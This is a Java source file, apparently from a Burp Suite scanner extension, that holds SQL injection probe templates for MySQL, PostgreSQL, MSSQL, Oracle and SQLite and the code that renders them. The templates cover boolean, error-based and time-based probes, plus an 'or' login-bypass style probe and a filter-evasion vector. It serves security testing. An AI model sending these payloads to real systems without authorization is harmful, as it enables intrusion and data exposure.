package burp.core;

import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;

/**
 * 深度检测的 payload 模板与渲染（模板全集、检测节奏来自 01-sqli.md）
 *
 * 占位符：
 *  - [Origin]       原参数值，拼接在 payload 前（无此占位符的模板整体替换原值）
 *  - [Space]        空白位，渲染为 /*&#42;/（各数据库通用，且无需 URL 编码）
 *  - [SleepTime]    时间盲注秒数，真假对成对：0 / sleepSeconds
 *  - [LoopN]        SQLite 递归循环上限：对照包 1000，睡眠包 sleepSeconds * 300 万
 *  - [RandStr]      字母；真包里各处相同，假包里两处不同，其余渲染各处相同（固定值，保证可复现）
 *  - [RandInt]      整数；同上（固定值）
 *  - [CustomInt.N]  报错回显标记：按模板内容固定的整数，同一模板每次渲染同一个标记
 *
 * 渲染结果按 URL 表单写法书写（与 01-sqli.md 的实测渲染一致）：模板原文里的 + 表示空格。
 * 发往不同位置时由 Payloads / RequestBuilder 负责编码，服务器收到的都是同一个 payload。
 *
 * 本类不依赖 Burp 接口，可单独自测。
 */
public final class DeepTemplates {

    private DeepTemplates() {
    }

    /** 时间盲注睡眠秒数（对照包为 0）。慢站调大可减少网络抖动误判 */
    public static volatile int sleepSeconds = 5;

    // ---- 模板占位符的固定取值。固定而非随机：同一请求反复扫描时发出的 payload 完全一致，几次结果才能直接对比 ----
    // 真假对：真包两处取值相同（1=1、'o'='o'），假包两处不同（2=5、'a'='b'）
    private static final char TRUE_LETTER = 'o';
    private static final char FALSE_LETTER_A = 'a';
    private static final char FALSE_LETTER_B = 'b';
    private static final int TRUE_INT = 1;
    private static final int FALSE_INT_A = 2;
    private static final int FALSE_INT_B = 5;
    /** 非真假对渲染（时间盲注、单发探针）用的固定取值，与 01-sqli.md 实测渲染一致（RECEIVE_MESSAGE('o',5)='o） */
    private static final char PLAIN_LETTER = 'o';
    private static final int PLAIN_INT = 1;
    /** 基准探针把原值整体换成的固定串（20 位小写字母） */
    private static final String BASELINE_PROBE = "xzhsqlbaselineprobex";

    /** 渲染变体 */
    public static final int PLAIN = 0;
    public static final int TRUE = 1;
    public static final int FALSE = 2;
    public static final int SLEEP_ZERO = 3;
    public static final int SLEEP_N = 4;

    public static final String SPACE = "/**/";

    /** 宽字节/转义探针：前者多一个 GBK 高位字节的汉字，两包响应不同说明引号被转义的方式变了 */
    public static final String WIDE_GBK_SUFFIX = "鎈'\"\\(";
    public static final String WIDE_PLAIN_SUFFIX = "'\"\\(";

    /** 一条模板 */
    public static final class Probe {
        /** 命中后写入状态列的类型 */
        public final String type;
        /** 说明（上下文/数据库） */
        public final String note;
        public final String template;
        /** 单发探针渲染时用的变体（成对的由检测流程分别用 TRUE / FALSE 渲染） */
        public final int variant;

        Probe(String type, String note, String template) {
            this(type, note, template, PLAIN);
        }

        Probe(String type, String note, String template, int variant) {
            this.type = type;
            this.note = note;
            this.template = template;
            this.variant = variant;
        }

        /** 无 [Origin] 的模板整体替换原值 */
        public boolean replacesValue() {
            return !template.contains("[Origin]");
        }
    }

    /** 一次渲染的结果 */
    public static final class Rendered {
        /** 要发送的完整值（原值 + 模板，或模板本身） */
        public final String text;
        /** 追加在原值后面的部分，用于抹掉页面回显 */
        public final String appended;
        /** 本次渲染用的 [CustomInt]，用于核对报错回显 */
        public final String customInt;

        Rendered(String text, String appended, String customInt) {
            this.text = text;
            this.appended = appended;
            this.customInt = customInt;
        }
    }

    // ------------------------------------------------------------------
    // 一、布尔盲注（真假成对）
    // ------------------------------------------------------------------

    public static final Probe[] BOOL_PAIRS = {
            new Probe("bool_num", "数值型", "[Origin][Space]and+[RandInt]=[RandInt]"),
            new Probe("bool_quote", "单引号", "[Origin]'and'[RandStr]'='[RandStr]"),
            new Probe("bool_dquote", "双引号", "[Origin]\"and\"[RandStr]\"=\"[RandStr]"),
    };

    /**
     * 单发探针（只有真包、没有配对的假包）：单独一包不足以定性，只作参考，不计入命中。
     * or 型会放行查询条件、可能改变业务结果（如登录绕过、返回全量数据），所以用 TRUE 变体渲染（N=N）。
     */
    public static final Probe[] BOOL_SINGLES = {
            new Probe("bool_num", "数值型子查询", "[Origin][Space]and(select+1)>0"),
            new Probe("bool_num", "MySQL cast 数值型", "[Origin][Space]and[Space]cast(md5('[CustomInt.1]')as[Space]int)>0"),
            new Probe("bool_quote", "MySQL cast 单引号",
                    "[Origin]'and(select'1'from[Space]cast(md5([CustomInt.1])as[Space]int))>'0"),
            new Probe("bool_num", "or 型", "[Origin][Space]or[Space][RandInt]=[RandInt]--[Space]a", TRUE),
    };

    // ------------------------------------------------------------------
    // 二、报错注入（md5 回显标记）
    // ------------------------------------------------------------------

    public static final Probe[] ERROR = {
            // md5 放在 concat 最前面：extractvalue 的报错回显最多显示 32 个字符，md5 恰好占满，
            // 前面加 ~ 会被截掉最后一位导致永远匹配不上（MariaDB/MySQL 同样行为）
            new Probe("err_mysql", "MySQL extractvalue 单引号",
                    "[Origin]'and[Space]extractvalue(1,concat(md5([CustomInt.1]),char(126)))and'"),
            // 不含 extractvalue 关键字的等价向量：目标拦截 extractvalue / updatexml 时仍能拿到回显
            new Probe("err_mysql", "MySQL floor 双查询(无extractvalue关键字,可绕过滤)",
                    "[Origin]'and(select+1+from(select+count(*),concat(md5([CustomInt.1]),0x7e,floor(rand(0)*2))x"
                            + "+from+information_schema.tables+group+by+x)a)and'"),
            new Probe("err_mysql", "MySQL extractvalue 无前缀",
                    "extractvalue(1,concat(md5([CustomInt.1]),char(126)))"),
            new Probe("err_mssql", "MSSQL HashBytes 单引号",
                    "[Origin]'and[Space]convert(int,sys.fn_sqlvarbasetostr(HashBytes('MD5','[CustomInt.1]')))>'0"),
            new Probe("err_mssql", "MSSQL HashBytes 无前缀",
                    "convert(int,sys.fn_sqlvarbasetostr(HashBytes('MD5','[CustomInt.1]')))"),
    };

    // ------------------------------------------------------------------
    // 三~七、时间盲注 / 延迟指纹（0 / N 秒成对）
    // ------------------------------------------------------------------

    /** SQLite 没有睡眠函数：用递归计数循环烧 CPU 做延迟，速度受主机负载影响，倍数可能要按目标调 */
    public static final long SQLITE_LOOP_FACTOR = 3_000_000L;
    /** 对照包（0 秒）用的循环上限 */
    public static final long SQLITE_LOOP_ZERO = 1_000L;

    public static final Probe[] TIME = {
            // MySQL
            new Probe("time_mysql", "MySQL sleep 无前缀",
                    "(select*from(select+sleep([SleepTime])union[Space]select+1)a)"),
            new Probe("time_mysql", "MySQL sleep 单引号",
                    "[Origin]'and(select*from(select+sleep([SleepTime]))a[Space]union[Space]select+1)='"),
            new Probe("time_mysql", "MySQL sleep 双引号",
                    "[Origin]\"and(select*from(select+sleep([SleepTime]))a[Space]union[Space]select+1)=\""),
            new Probe("time_mysql", "MySQL sleep 反引号",
                    "[Origin]`and(select*from(select+sleep([SleepTime]))a[Space]union[Space]select+1)#"),
            // PostgreSQL
            new Probe("time_pg", "PostgreSQL pg_sleep 数值型",
                    "[Origin][Space]and(select+1[Space]from[Space]pg_sleep([SleepTime]))>0[Space]"),
            new Probe("time_pg", "PostgreSQL pg_sleep 单引号",
                    "[Origin]'[Space]and(select'1'from[Space]pg_sleep([SleepTime]))::text>'0"),
            new Probe("time_pg", "PostgreSQL pg_sleep 拼接",
                    "[Origin]'||(select'1'from[Space]pg_sleep([SleepTime]))::text||'[RandStr]"),
            new Probe("time_pg", "PostgreSQL pg_sleep 拼接带分号",
                    "[Origin]'||(select'1'from[Space]pg_sleep([SleepTime]))::text||'[RandStr]';"),
            // MSSQL
            new Probe("time_mssql", "MSSQL waitfor 数值型",
                    "[Origin][Space]and(select+1)>0waitfor[Space]delay'0:0:[SleepTime]'[Space]"),
            new Probe("time_mssql", "MSSQL waitfor 单引号",
                    "[Origin]'and(select+1)>0waitfor[Space]delay'0:0:[SleepTime]"),
            new Probe("time_mssql", "MSSQL waitfor 分号",
                    "[Origin];waitfor[Space]delay'0:0:[SleepTime]'[Space]--[Space]"),
            new Probe("time_mssql", "MSSQL waitfor 括号加分号",
                    "[Origin]);waitfor[Space]delay'0:0:[SleepTime]'[Space]--[Space]"),
            new Probe("time_mssql", "MSSQL waitfor 单引号注释",
                    "[Origin]'[Space]and(select+1)>0waitfor[Space]delay'0:0:[SleepTime]'[Space]--[Space]"),
            // Oracle
            new Probe("time_oracle", "Oracle DBMS_PIPE 数值型",
                    "[Origin][Space]and[Space][RandInt]=DBMS_PIPE.RECEIVE_MESSAGE('[RandStr]',[SleepTime])"),
            new Probe("time_oracle", "Oracle DBMS_PIPE 单引号",
                    "[Origin]'[Space]and[Space]DBMS_PIPE.RECEIVE_MESSAGE('[RandStr]',[SleepTime])='[RandStr]"),
            // SQLite：没有睡眠函数，用递归计数循环做延迟（CPU 计数型）。达梦/人大金仓分别与 Oracle/PostgreSQL
            // 语法兼容，命中的是 time_oracle / time_pg 家族指纹
            new Probe("time_sqlite", "SQLite 重递归查询（CPU 计数，速度受主机影响）",
                    "[Origin][Space]and[Space](select+count(*)+from+(with+recursive+t(x)as(values(1)"
                            + "union+all+select+x+1+from+t+where+x<[LoopN]))select+x+from+t)>0"),
    };

    // ------------------------------------------------------------------
    // 渲染
    // ------------------------------------------------------------------

    /**
     * 渲染一条模板
     * @param variant PLAIN / TRUE / FALSE / SLEEP_ZERO / SLEEP_N
     */
    public static Rendered render(String template, String origin, int variant) {
        // 报错回显标记：按模板内容固定（同一模板每次渲染同一个 md5 标记，不同模板互不相同），
        // 页面回显了它才算命中，可复现、也不会因巧合误伤别的模板
        String customInt = String.valueOf(100000000L + Math.abs((long) template.hashCode()) % 899999999L);

        int randIntUses = 0;
        int randStrUses = 0;
        StringBuilder sb = new StringBuilder(template.length() + 32);
        int i = 0;
        while (i < template.length()) {
            int open = template.indexOf('[', i);
            if (open < 0) {
                sb.append(template, i, template.length());
                break;
            }
            sb.append(template, i, open);
            int close = template.indexOf(']', open);
            if (close < 0) {
                sb.append(template.substring(open));
                break;
            }
            String ph = template.substring(open, close + 1);
            if (ph.equals("[Origin]")) {
                sb.append(origin);
            } else if (ph.equals("[Space]")) {
                sb.append(SPACE);
            } else if (ph.equals("[SleepTime]")) {
                sb.append(variant == SLEEP_N ? String.valueOf(sleepSeconds) : "0");
            } else if (ph.equals("[LoopN]")) {
                // SQLite 递归循环上限：对照包几乎瞬时，睡眠包按秒数放大（CPU 计数型延迟）
                sb.append(variant == SLEEP_N
                        ? String.valueOf(sleepSeconds * SQLITE_LOOP_FACTOR) : String.valueOf(SQLITE_LOOP_ZERO));
            } else if (ph.equals("[RandStr]")) {
                if (variant == TRUE) {
                    sb.append(TRUE_LETTER);
                } else if (variant == FALSE) {
                    sb.append(randStrUses++ == 0 ? FALSE_LETTER_A : FALSE_LETTER_B);
                } else {
                    sb.append(PLAIN_LETTER);
                }
            } else if (ph.equals("[RandInt]")) {
                if (variant == TRUE) {
                    sb.append(TRUE_INT);
                } else if (variant == FALSE) {
                    sb.append(randIntUses++ == 0 ? FALSE_INT_A : FALSE_INT_B);
                } else {
                    sb.append(PLAIN_INT);
                }
            } else if (ph.startsWith("[CustomInt")) {
                sb.append(customInt);
            } else {
                sb.append(ph); // 未知占位符原样保留
            }
            i = close + 1;
        }

        String text = sb.toString();
        String appended = template.contains("[Origin]") && text.startsWith(origin)
                ? text.substring(origin.length()) : text;
        return new Rendered(text, appended, customInt);
    }

    /** 时间盲注判定阈值（毫秒）：比对照包慢 N 秒以上算候选，留 0.5 秒给网络抖动 */
    public static long timeThresholdMs() {
        return sleepSeconds * 1000L - 500L;
    }

    // ------------------------------------------------------------------
    // 工具
    // ------------------------------------------------------------------

    /** 基准探针把原值整体换成的串：固定返回 BASELINE_PROBE（长度不符时按它循环取字符） */
    public static String randomString(int length) {
        StringBuilder sb = new StringBuilder(length);
        for (int i = 0; i < length; i++) {
            sb.append(BASELINE_PROBE.charAt(i % BASELINE_PROBE.length()));
        }
        return sb.toString();
    }

    /** md5 的 32 位小写十六进制 */
    public static String md5Hex(String s) {
        try {
            byte[] d = MessageDigest.getInstance("MD5").digest(s.getBytes(StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder(32);
            for (byte b : d) {
                sb.append(Character.forDigit((b >> 4) & 0xf, 16)).append(Character.forDigit(b & 0xf, 16));
            }
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }
}
